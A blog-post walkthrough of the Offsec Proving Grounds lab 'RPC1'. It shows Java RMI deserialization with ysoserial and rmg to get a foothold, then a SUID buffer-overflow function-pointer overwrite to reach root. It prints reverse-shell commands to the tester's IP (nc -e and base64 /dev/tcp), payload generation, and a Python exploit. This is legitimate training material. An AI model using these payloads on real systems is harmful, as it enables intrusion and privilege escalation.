---
layout: post
title: "Offsec Proving Grounds - Rpc1 Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-11-29
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, java-rmi, deserialization, ysoserial, rmg]
img: ":2026-11-29-rpc1/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**RPC1** — Linux · Intermediate Difficulty

Attack surface: java-rmi, deserialization, ysoserial, rmg, bof, function-pointer.

**local.txt:** `e41603d666dbc83e2063d291d6831073`
**proof.txt:** `28a113612d1cb7d965abcbd4c6a1b991`

IP: 192.168.125.236
Kali: 192.168.45.218
Description: Java RMI deserialization (ysoserial CommonsCollections6 via rmg) → shell as rmi-runner → SUID /usr/bin/rmi-manage BOF → function pointer overwrite with system() → binary calls setuid(0) internally → system(argv[0]) as root

local.txt flag: e41603d666dbc83e2063d291d6831073
proof.txt flag: 28a113612d1cb7d965abcbd4c6a1b991

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

## Vulnerabilities

| Vulnerability | Service | Impact |
|---|---|---|
| Java RMI deserialization (ysoserial CommonsCollections6, apache-commons-collections 3.x) | Java RMI registry port 1099 / object endpoint port 41349 | RCE as rmi-runner |
| SUID binary BOF → function pointer overwrite (gets() into .bss, rdx slot at offset 16) | /usr/bin/rmi-manage (SUID root) | Local privilege escalation → root |

## Attack Chain

1. Rustscan → ports 22 (SSH), 1099 (Java RMI registry), 41349 (RMI object)
2. RMI registry exposes `MessengerService`
3. Use `rmg` to enumerate methods → exploit deserialization with ysoserial gadget chain → shell

# Recon

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

```
PORT      STATE SERVICE
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5
1099/tcp  open  java-rmi Java RMI registry
  MessengerService → @127.0.0.1:41349
41349/tcp open  java-rmi Java RMI object endpoint
```

RMI registry (1099) has `MessengerService` registered, bound to localhost:41349.

# Initial Foothold

## Java RMI Deserialization

### Step 1 — Enumerate RMI registry with rmg

```bash
# List all registered objects
rmg enum $ip 1099

# Guess callable methods on MessengerService
rmg guess $ip 1099
```

### Step 2 — Test deserialization on registry and object endpoints

```bash
# Try deserialization on the RMI registry itself (port 1099)
# CommonsCollections6 works without version constraints (no @serialVersionUID check)
rmg serial $ip 1099 CommonsCollections6 'nc -e /bin/bash 192.168.45.218 4444' --yso /opt/ysoserial.jar

# If registry is not vulnerable, target the object endpoint directly
rmg serial $ip 1099 CommonsCollections6 'nc -e /bin/bash 192.168.45.218 4444' --yso /opt/ysoserial.jar --bound-name MessengerService
```

### Step 3 — Alternative: raw ysoserial + nc

```bash
# Generate payload
java -jar /opt/ysoserial.jar CommonsCollections6 'nc -e /bin/bash 192.168.45.218 4444' > payload.ser

# Deliver directly via rmg
rmg serial $ip 1099 --payload-file payload.ser --bound-name MessengerService
```

### Step 4 — If nc -e not available, use mkfifo

```bash
rmg serial $ip 1099 CommonsCollections6 'bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjIxOC80NDQ0IDA+JjE=}|{base64,-d}|{bash,-i}' --yso /opt/ysoserial.jar
```

Base64 of: `bash -i >& /dev/tcp/192.168.45.218/4444 0>&1`

```bash
echo -n 'bash -i >& /dev/tcp/192.168.45.218/4444 0>&1' | base64
```

### Listener

```bash
nc -nlvp 4444
```

### rmg location check

```bash
which rmg
rmg --help
# or
java -jar /opt/rmg/rmg.jar --help
```

## privsec

### SUID Binary — `/usr/bin/rmi-manage` BOF → function pointer overwrite

> **COMPLETED 2026-11-29**
>
> local.txt: `e41603d666dbc83e2063d291d6831073`
> proof.txt: `28a113612d1cb7d965abcbd4c6a1b991`
>
> **Final chain:** Java RMI deserialization (CommonsCollections6) → shell as rmi-runner → SUID `/usr/bin/rmi-manage` BOF → function pointer overwrite with `system()` → binary calls `setuid(0)` internally → `system(argv[0])` runs as root → flag captured.

**Confirmed addresses (ASLR=0, fixed):**

- libc base: `0x7ffff7dc9000`
- `system()`: `0x7ffff7e20290`
- `/bin/sh` in libc: offset `1787325` (0x1b45bd) → absolute `0x7ffff7f7d5bd`

**Latest GDB result (40-char cyclic pattern):**

```
Program received signal SIGSEGV, Segmentation fault.
0x00005555555555ba in main ()
   0x5555555555b6 <main+429>:    lock mov %rax,%rdi
=> 0x5555555555ba <main+433>:    callq  *%rdx
rax = 0x7fffffffe864  rdx = 0x4646464645454545
rdi = 0x7fffffffe864  rsp = 0x7fffffffe530  rbp = 0x7fffffffe560
```

**rdi verification (non-crash run):**

```
x/s $rax → "/usr/bin/rmi-manage"
rax = 0x7fffffffe864 = argv[0]
rdx = 0x5555555553d0  (original function pointer, in binary)
```

rdi is **argv[0]**, not our input buffer. Putting `/bin/sh\x00` at the start of input won't work — rdi is set before we can control it.

**Key finding — buffer is in `.bss`, not on the stack:**

GDB confirms `gets()` writes to `uinput` at `0x555555558030` (`.bss` global variable) — NOT a stack buffer. Confirmed by: `break gets` → `rdi = 0x555555558030 <uinput>`.

Break at `retq`: `[rsp] = 0x00007ffff7df2083` — original `__libc_start_main+243` return address, unchanged by our payload. Bytes 24+ of our payload write into `.bss` only. Return-address ROP does not work, regardless of offset.

**Register state at `callq *%rdx` (confirmed via GDB):**

- `r14 = 0`, `r15 = 0`, `rcx = 0`, `r9 = 0`
- `rdi = argv[0] = "/usr/bin/rmi-manage"` (not controllable via overflow)

One-gadgets requiring `r15 == NULL` or `r14 == NULL` should satisfy constraints.

**Exploit history — what was tried and why it failed:**

| Attempt | Result | Root cause |
|---|---|---|
| ROP via return address (ret gadget at bytes 16–23) | No shell | Both gets() buffers in `.bss`; stack unaffected |
| one-gadget `0xe3b01` via `callq *%rdx` | bash PID 2968 spawned, uid=1000 | bash drops SUID (ruid=1000 ≠ euid=0, no -p flag) |
| Overflow second gets() with 200 B's | No segfault, clean exit | Second buffer also in `.bss` |
| GDB break at `callq` + `call setuid(0)` + `system("cp /bin/bash...")` | rootbash owned by rmi-runner (uid=1001), not root | ptrace strips SUID from SUID inferior — setuid(0) in GDB inferior ran as uid=1000; cp/chmod ran as rmi-runner |

**one_gadget results** (Kali: `~/.local/share/gem/ruby/3.3.0/bin/one_gadget -f r15=0 /tmp/target_libc.so`):

```
0xe3b01 execve("/bin/sh", r15, rdx)   r15=0 ✓  rdx=gadget addr → bash drops SUID
0xe3b04 execve("/bin/sh", rsi, rdx)   rsi unknown
0xe3bf0 execve("/bin/sh", r15, r12)   r15=0 ✓  r12 unknown
```

Gadget `0xe3b01` → absolute `0x7ffff7eacb01`. Bash spawned but dropped SUID — same problem as `system("/bin/sh")`.

**Why bash drops SUID:** `execve("/bin/sh", NULL, ...)` with no `-p` flag → bash detects ruid(1000) ≠ euid(0) → drops euid to ruid → uid=1000. Applies to both dash and bash.

**Second gets() buffer — also in `.bss`:** Test with `1 + B×200` as second input produced no segfault. Both gets() calls use global `.bss` buffers. Stack is unreachable from either input.

**GDB approach (FAILED — ptrace strips SUID):**

GDB uses ptrace to control the inferior. When ptrace attaches to a SUID binary, the kernel strips SUID — the inferior runs as the calling user (uid=1000), not as root. `call setuid(0)` in GDB inferior failed silently; cp/chmod ran as rmi-runner. rootbash ended up owned by rmi-runner, not root.

---

**New hypothesis — `system()` FP + argv[0] control:**

At `callq *%rdx`, `rdi = argv[0]` (confirmed via GDB). The binary's flow is:

1. `gets()` → uinput (`.bss`)
2. Some internal processing — likely includes `setuid(0)` (explains why lab description says "system('/bin/bash') gives root")
3. `callq *%rdx` → fires function pointer with `rdi = argv[0]`

If the binary calls `setuid(0)` before the FP fires: ruid=euid=0 at that point. Overwriting rdx with `system()` and invoking the binary with `argv[0]` = desired command → `system(argv[0])` runs as actual root (no SUID dropping because ruid=euid=0).

**Step 1 — Verify with `id` (run after foothold):**

```python
import os, struct

SYSTEM  = 0x7ffff7e20290
PAYLOAD = b'A' * 16 + struct.pack('<Q', SYSTEM) + b'\n' + b'1\n'

r, w = os.pipe()
pid = os.fork()
if pid == 0:
    os.close(r)
    os.write(w, PAYLOAD)
    os.close(w)
    os._exit(0)
os.close(w)
os.dup2(r, 0)
os.close(r)
os.execv('/usr/bin/rmi-manage', ['id', '-i'])
```

Expected: prints `uid=0(root)` if binary calls setuid(0) internally.

**Step 2 — Capture proof (if Step 1 confirms uid=0):**

Change `argv[0]` to the proof capture command:

```python
os.execv('/usr/bin/rmi-manage', ['hostname && whoami && cat /root/proof.txt && ip a', '-i'])
```

Or use a reverse shell / SUID bash copy if the command contains characters that cause issues:

```python
os.execv('/usr/bin/rmi-manage', ['cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash', '-i'])
# then: /tmp/rootbash -p
```

**exploit_bof.py implements this — run with:**

```bash
python3 exploit_bof.py
```

---

**Key facts (binary):**

- SUID root: `-rwsr-xr-x 1 root root /usr/bin/rmi-manage`
- ASLR disabled: `randomize_va_space = 0`
- No stack canary (clean segfault, no "stack smashing detected")
- `gets()` — both reads use global `.bss` buffers: `uinput` @ `0x555555558030` (first) and minutes buffer (second) also in `.bss` — stack unreachable from either input
- `system("/usr/bin/systemctl %s rmi")` — input goes to `atoi()` / `sleep()`, NOT into system() (command injection ruled out)
- Buffer boundary: 15 chars → clean exit, 16 chars → segfault

---

## Research Notes

### Java RMI Attack Surface

Java RMI (Remote Method Invocation) exposes a registry (default port 1099) that lists available remote objects. Registered objects have their actual endpoint on a separate port (41349 here).

**Two deserialization targets:**

1. **Registry itself** — if the registry deserializes lookup arguments (older Java versions)
2. **Object endpoint** — if remote methods accept `Object` / `Serializable` parameters

**rmg (remote-method-guesser)** automates:

- `rmg enum` — enumerate registry, security managers, JEP290 filters
- `rmg guess` — brute-force method signatures on remote objects
- `rmg serial` — deliver ysoserial payloads to registry or object endpoints
- `rmg call` — invoke specific methods with crafted arguments

**Common gadget chains (try in order):**

- `CommonsCollections6` — works with Commons Collections 3.x/4.x, no Java version restriction
- `CommonsCollections1` — requires Java < 8u71
- `Spring1`, `Spring2` — if Spring on classpath

---

## Lessons Learned

### execve("/bin/sh") drops SUID — both dash and bash

**What happened:** One-gadget fired (bash PID 2968 spawned, confirmed by tcsetattr error). `id` showed uid=1000. The shell was alive but running as rmi-runner, not root.

**Root cause:** `execve("/bin/sh", NULL, ...)` with no `-p` flag causes both dash and bash to detect ruid(1000) ≠ euid(0) and reset euid to ruid. The SUID privilege is silently dropped before the shell prompt appears.

**Fix options:**

1. Call `setuid(0)` before `execve` → sets ruid=euid=0, shell has nothing to drop
2. Pass `-p` in argv → `execve("/bin/sh", ["/bin/sh", "-p", NULL], ...)` → shell preserves SUID
3. GDB break + `call setuid(0)` in SUID inferior context (chosen approach here)

**General rule:** Any time you get a shell from a SUID binary via `execve("/bin/sh")` or `system("/bin/sh")` and see uid=RUID instead of uid=0, the shell dropped SUID. Fix by calling `setuid(0)` first OR by passing `-p` to the shell.

---

### Gets() buffer location — global .bss vs stack frame

**What happened:** Assumed `gets()` wrote into a stack buffer and computed `RET_OFFSET` from rsp. Despite correct offset math, the return address on the stack was never modified. ROP chain never fired.

**Key diagnosis:** `break gets` in GDB → `rdi = 0x555555558030 <uinput>`. That address is in `.bss` (a global named `uinput`). Break at `retq` → `[rsp]` holds original `__libc_start_main+243` untouched.

**Consequence:** Bytes 24+ of payload go into `.bss` only. Return address unaffected. No amount of RET_OFFSET tuning works — the primitive is fundamentally different from a stack overflow.

**Fix:** One-gadget at bytes 16–23 (the rdx slot). `callq *%rdx` jumps to `execve("/bin/sh", ...)` directly — no return-address involvement.

**General rule:** Before computing RET_OFFSET, verify the buffer is on the stack. Run `break gets` (or `break read`) in GDB and check `rdi`. If `rdi` points into `.bss`/`.data`/`.rodata`, the overflow can't reach the return address — only the function pointer overwrite primitive exists.

---

### ctypes `_FuncPtr` TypeError when reading function addresses

**Error:**

```
TypeError: '_FuncPtr' object cannot be interpreted as an integer
```

**What happened:** `libc.system` via ctypes returns a typed `_FuncPtr` object — a callable wrapper — not a raw integer. Calling `hex()` or doing math on it directly fails.

**Fix:** Cast to `ctypes.c_void_p` first to strip the function-pointer type and get the underlying address as a plain Python int:

```python
import ctypes
libc = ctypes.CDLL('/lib/x86_64-linux-gnu/libc.so.6')
system_addr = ctypes.cast(libc.system, ctypes.c_void_p).value
print('system:', hex(system_addr))
```

**Why it works:** `ctypes.c_void_p` is an untyped pointer. Casting any `_FuncPtr` to it tells ctypes "treat this as just an address, not a typed callable", which then exposes `.value` as a Python int you can pass to `hex()`, `struct.pack()`, etc.

**General rule:** Whenever ctypes gives you a function-pointer object and you need the numeric address, always use `ctypes.cast(ptr, ctypes.c_void_p).value`.

---

### SUID binary calls setuid(0) internally — argv[0] controls system() argument

**What happened:** One-gadget fired but dropped SUID (ruid≠euid). GDB failed due to ptrace stripping SUID. Eventually noticed: `rdi = argv[0]` at `callq *%rdx`. Hypothesis: binary calls `setuid(0)` before the FP fires, then `system(argv[0])`. Tested with `argv[0]='id'` → `uid=0(root)`. Confirmed.

**Root cause:** The binary's internal flow sets ruid=euid=0 via `setuid(0)` before reaching the function pointer. When we overwrite rdx with `system()`, it executes `system(argv[0])` as actual root (ruid=euid=0, no SUID dropping). The key insight is that after `setuid(0)` sets both IDs, there's nothing for the shell to drop — it's already fully root.

**Exploit:** Fork → write payload to pipe → `os.execv('/usr/bin/rmi-manage', [command, '-i'])`. The command string becomes argv[0], which rdi points to at callq time. `system()` calls `/bin/sh -c argv[0]` → shell metacharacters (`&&`, `;`, etc.) work normally.

**General rule:** When a SUID binary has a function pointer overwrite and rdi = argv[0] at the call site, test `system()` as the FP with `argv[0] = 'id'`. If the binary calls `setuid(0)` internally, you get uid=0 without any gadget chains. Use `os.execv()` with a custom argv array — not GDB (ptrace strips SUID).

---

### ptrace strips SUID — GDB cannot exploit SUID binaries

**What happened:** Ran GDB exploit: break at `callq`, `call setuid(0)`, `call system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash")`. rootbash ended up owned by rmi-runner (uid=1001), not root. GDB reported no errors.

**Root cause:** The kernel strips SUID privileges when ptrace attaches to a SUID binary. The inferior process runs as the attaching user (uid=1000), not as the binary's SUID owner. `setuid(0)` inside GDB inferior silently fails (EPERM) or becomes a no-op — SUID was never active. All subsequent calls (cp, chmod) ran as uid=1000.

**Fix:** Do not use GDB to exploit SUID binaries. Invoke the binary directly (without ptrace) so the kernel honors the SUID bit. Use `os.execv()` or pipe-to-stdin from a non-GDB process.

**General rule:** Any time rootbash ownership comes back as the invoking user instead of root after a GDB-based SUID exploit, the attack failed due to ptrace SUID stripping. Switch to direct invocation (fork/pipe/execv).

---

### BOF crash type identification — function pointer vs return address

**What happened:** Assumed classic return-address overwrite (ret2libc with pop-rdi gadget). GDB showed crash at `callq *%rdx` with `rdx` = our pattern bytes — not at `retq` with `rip` = our pattern.

**Key distinction:**

| Crash type | GDB indicator | Exploit approach |
|---|---|---|
| Return address overwrite | crash at `retq`, rip = pattern bytes | classic ret2libc, need ROP |
| Function pointer overwrite | crash at `callq *%reg`, reg = pattern bytes | direct — put target addr in that reg slot |

**Lesson:** Always check the crashing instruction, not just what register has your bytes. A function pointer overwrite is simpler — no gadgets needed, one offset controls the call destination directly.
